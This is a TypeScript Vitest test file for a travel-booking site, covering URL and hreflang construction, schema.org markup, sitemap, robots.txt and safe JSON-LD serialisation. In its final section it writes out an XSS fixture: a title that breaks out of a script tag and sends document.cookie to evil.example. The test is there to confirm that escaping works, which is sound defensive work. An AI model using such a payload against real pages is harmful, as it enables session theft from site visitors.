import { describe, expect, it } from 'vitest';
import {
  assertNoFabricatedRating,
  breadcrumbJsonLd,
  experienceJsonLd,
  formatPrice,
  organisationJsonLd,
  serialiseJsonLd,
} from './structured-data';
import {
  DEFAULT_LOCALE,
  TRAVELLER_LOCALES,
  buildAlternates,
  buildCanonical,
  buildPath,
  buildRobotsTxt,
  buildSitemapXml,
  isTravellerLocale,
} from './urls';

const SITE = 'https://aslivo.example';

describe('URL construction', () => {
  it.each([
    [{ locale: 'fr' as const, destination: 'marrakech' }, '/fr/marrakech/'],
    [
      { locale: 'fr' as const, destination: 'marrakech', theme: 'desert-agafay' },
      '/fr/marrakech/desert-agafay/',
    ],
    [
      {
        locale: 'fr' as const,
        destination: 'marrakech',
        theme: 'desert-agafay',
        experience: 'diner-spectacle-quad',
      },
      '/fr/marrakech/desert-agafay/diner-spectacle-quad/',
    ],
    [
      { locale: 'fr' as const, destination: 'marrakech', guide: 'agafay-ou-merzouga' },
      '/fr/marrakech/guide/agafay-ou-merzouga/',
    ],
    [{ locale: 'en' as const, destination: 'marrakech' }, '/en/marrakech/'],
  ])('builds %o as %s', (parts, expected) => {
    expect(buildPath(parts)).toBe(expected);
  });

  it('always ends with a slash', () => {
    // With and without are two URLs for one page, splitting ranking signals.
    expect(buildPath({ locale: 'fr' })).toBe('/fr/');
  });

  it('builds an absolute canonical', () => {
    expect(buildCanonical(SITE, { locale: 'fr', destination: 'marrakech' })).toBe(
      'https://aslivo.example/fr/marrakech/',
    );
  });

  it('recognises only the locales actually served', () => {
    expect(isTravellerLocale('fr')).toBe(true);
    expect(isTravellerLocale('en')).toBe(true);
    // Spanish arrived in Phase 20 (EF-323): the second source market, arriving
    // through the north.
    expect(isTravellerLocale('es')).toBe(true);
    // Arabic stays out. It is served in the operator space, where the whole
    // interface is right-to-left; adding it here means an RTL layout for the
    // entire public catalogue, which is scope of its own.
    expect(isTravellerLocale('ar')).toBe(false);
    expect(isTravellerLocale('de')).toBe(false);
  });
});

describe('hreflang', () => {
  const alternates = buildAlternates(SITE, { destination: 'marrakech' });

  it('declares every served locale', () => {
    // Derived from TRAVELLER_LOCALES rather than listed again: a locale added
    // to the platform and forgotten here would ship a hreflang cluster that
    // omits it, and a cluster that is not reciprocal is ignored entirely.
    expect(alternates.map((a) => a.hreflang)).toEqual(['fr', 'en', 'es', 'x-default']);
  });

  it('points x-default at the primary market', () => {
    const xDefault = alternates.find((a) => a.hreflang === 'x-default');
    const french = alternates.find((a) => a.hreflang === DEFAULT_LOCALE);

    expect(xDefault?.href).toBe(french?.href);
  });

  it('is reciprocal — every alternate resolves to a real page path', () => {
    // A page declaring an alternate that does not declare it back is ignored,
    // and the whole cluster loses the signal.
    //
    // The locale set is derived rather than written out again. Spelling it here
    // makes adding a locale fail this test for the wrong reason — the cluster
    // is correct, the expectation is stale — and the fix is to edit the
    // expectation, which is how a test stops checking anything.
    const pattern = new RegExp(
      `^https://aslivo\\.example/(${TRAVELLER_LOCALES.join('|')})/marrakech/$`,
    );

    for (const alternate of alternates) {
      expect(alternate.href, alternate.hreflang).toMatch(pattern);
    }
  });

  it('uses absolute URLs', () => {
    expect(alternates.every((a) => a.href.startsWith('https://'))).toBe(true);
  });
});

describe('structured data', () => {
  const experience = {
    name: 'Dîner spectacle à Agafay',
    description: 'Soirée dans le désert d’Agafay avec dîner et spectacle.',
    url: `${SITE}/fr/marrakech/desert-agafay/diner-spectacle/`,
    images: [`${SITE}/media/agafay-1.avif`],
    offer: {
      priceCents: 62_000,
      currency: 'MAD',
      url: `${SITE}/fr/marrakech/desert-agafay/diner-spectacle/`,
      inStock: true,
    },
    operatorName: 'Agafay Nomad',
    city: 'Marrakech',
    durationMinutes: 300,
  };

  it('formats centimes as a decimal price', () => {
    expect(formatPrice(62_000)).toBe('620.00');
    expect(formatPrice(1)).toBe('0.01');
  });

  it('emits a Product with an Offer', () => {
    const jsonLd = experienceJsonLd(experience);

    expect(jsonLd['@type']).toBe('Product');
    expect(jsonLd['offers']).toMatchObject({
      '@type': 'Offer',
      price: '620.00',
      priceCurrency: 'MAD',
      availability: 'https://schema.org/InStock',
    });
  });

  it('marks a sold-out departure as such', () => {
    const jsonLd = experienceJsonLd({
      ...experience,
      offer: { ...experience.offer, inStock: false },
    });

    // The markup must match the page: claiming availability for a full
    // departure misleads the reader who trusted the rich result.
    expect((jsonLd['offers'] as Record<string, unknown>)['availability']).toBe(
      'https://schema.org/SoldOut',
    );
  });

  it('emits no rating for an experience that has none', () => {
    // Reviews exist as a feature now, but this experience has none. A
    // placeholder here would be markup that does not match the page, which
    // search engines act on.
    const jsonLd = experienceJsonLd(experience);

    expect(JSON.stringify(jsonLd)).not.toContain('aggregateRating');
    expect(() => assertNoFabricatedRating(jsonLd)).not.toThrow();
  });

  it('emits a rating backed by real reviews', () => {
    const jsonLd = experienceJsonLd({ ...experience, rating: { value: 4.63, count: 27 } });
    const rating = jsonLd['aggregateRating'] as Record<string, string>;

    expect(rating['ratingValue']).toBe('4.6');
    // The honest integer, never the weighted sum: the weighting decides how
    // much each review counts, not how many people wrote one.
    expect(rating['reviewCount']).toBe('27');
    expect(rating['bestRating']).toBe('5');
    expect(() => assertNoFabricatedRating(jsonLd)).not.toThrow();
  });

  it('emits no rating when the count is zero', () => {
    // `reviewCount: 0` beside a rating is invalid markup, and a rating with
    // nothing behind it is a fabrication whatever number it carries.
    const jsonLd = experienceJsonLd({ ...experience, rating: { value: 5, count: 0 } });

    expect(JSON.stringify(jsonLd)).not.toContain('aggregateRating');
  });

  it('refuses a rating with no reviews behind it', () => {
    const tampered = {
      ...experienceJsonLd(experience),
      aggregateRating: { '@type': 'AggregateRating', ratingValue: '4.8', reviewCount: '0' },
    };

    expect(() => assertNoFabricatedRating(tampered)).toThrow(/at least one real review/i);
  });

  it('refuses a rating outside the scale it declares', () => {
    // Either a bug or a different scale published under schema.org's; both
    // mislead a reader who sees five stars.
    const tampered = {
      ...experienceJsonLd(experience),
      aggregateRating: { '@type': 'AggregateRating', ratingValue: '9.4', reviewCount: '30' },
    };

    expect(() => assertNoFabricatedRating(tampered)).toThrow(/1–5 scale/i);
  });

  it('numbers breadcrumb positions from one, contiguously', () => {
    const jsonLd = breadcrumbJsonLd([
      { name: 'Accueil', url: `${SITE}/fr/` },
      { name: 'Marrakech', url: `${SITE}/fr/marrakech/` },
      { name: 'Désert d’Agafay', url: `${SITE}/fr/marrakech/desert-agafay/` },
    ]);

    const items = jsonLd['itemListElement'] as { position: number }[];

    expect(items.map((item) => item.position)).toEqual([1, 2, 3]);
  });

  it('describes the organisation', () => {
    const jsonLd = organisationJsonLd({ name: 'Aslivo', url: SITE });

    expect(jsonLd).toMatchObject({ '@type': 'Organization', name: 'Aslivo', url: SITE });
  });

  it('omits optional fields rather than emitting empty ones', () => {
    const jsonLd = organisationJsonLd({ name: 'Aslivo', url: SITE });

    expect(jsonLd).not.toHaveProperty('logo');
    expect(jsonLd).not.toHaveProperty('sameAs');
  });
});

describe('sitemap', () => {
  it('emits well-formed XML', () => {
    const xml = buildSitemapXml(SITE, [
      { path: '/fr/marrakech/', lastModified: new Date('2026-06-15T00:00:00Z') },
    ]);

    expect(xml).toContain('<?xml version="1.0" encoding="UTF-8"?>');
    expect(xml).toContain('<loc>https://aslivo.example/fr/marrakech/</loc>');
    expect(xml).toContain('<lastmod>2026-06-15</lastmod>');
  });

  it('carries the language cluster inline', () => {
    const xml = buildSitemapXml(SITE, [
      {
        path: '/fr/marrakech/',
        alternates: buildAlternates(SITE, { destination: 'marrakech' }),
      },
    ]);

    expect(xml).toContain('hreflang="fr"');
    expect(xml).toContain('hreflang="en"');
    expect(xml).toContain('hreflang="x-default"');
  });

  it('omits lastmod when it is unknown', () => {
    // A fabricated date tells a crawler to re-fetch pages that have not changed.
    expect(buildSitemapXml(SITE, [{ path: '/fr/' }])).not.toContain('<lastmod>');
  });
});

describe('robots.txt', () => {
  it('allows indexing in production and points at the sitemap', () => {
    const robots = buildRobotsTxt({ siteUrl: SITE, allowIndexing: true });

    expect(robots).toContain('Allow: /');
    expect(robots).toContain('Sitemap: https://aslivo.example/sitemap.xml');
  });

  it('blocks internal result pages', () => {
    const robots = buildRobotsTxt({ siteUrl: SITE, allowIndexing: true });

    // Thin, near-duplicate pages dilute the ones that deserve to rank.
    expect(robots).toContain('Disallow: /*?');
    expect(robots).toContain('Disallow: /api/');
  });

  it('blocks everything outside production', () => {
    // A staging deployment indexed alongside production competes with it for
    // the same queries and can outrank it.
    const robots = buildRobotsTxt({ siteUrl: SITE, allowIndexing: false });

    expect(robots).toContain('Disallow: /');
    expect(robots).not.toContain('Allow: /');
    expect(robots).not.toContain('Sitemap:');
  });
});

describe('serialiseJsonLd', () => {
  // The field an operator writes. A listing title is free text, reviewed by a
  // human who is checking whether the experience is real — not whether it
  // closes a script element.
  const hostile = {
    '@type': 'Product',
    name: 'Riad tour</script><script>fetch("https://evil.example/"+document.cookie)</script>',
  };

  it('leaves no closing script tag for an HTML parser to find', () => {
    const out = serialiseJsonLd(hostile);

    // The whole point: the block cannot be terminated early, so nothing after
    // it is ever parsed as markup.
    expect(out).not.toContain('</script>');
    expect(out).not.toContain('<');
  });

  it('still parses back to exactly what went in', () => {
    // Escaping that changed the data would be a different bug — the rich
    // result has to describe the page it is on.
    expect(JSON.parse(serialiseJsonLd(hostile))).toEqual(hostile);
  });

  it('round-trips ordinary content untouched', () => {
    const plain = { name: 'Balade en médina', description: 'Trois heures à pied.' };
    expect(JSON.parse(serialiseJsonLd(plain))).toEqual(plain);
  });
});
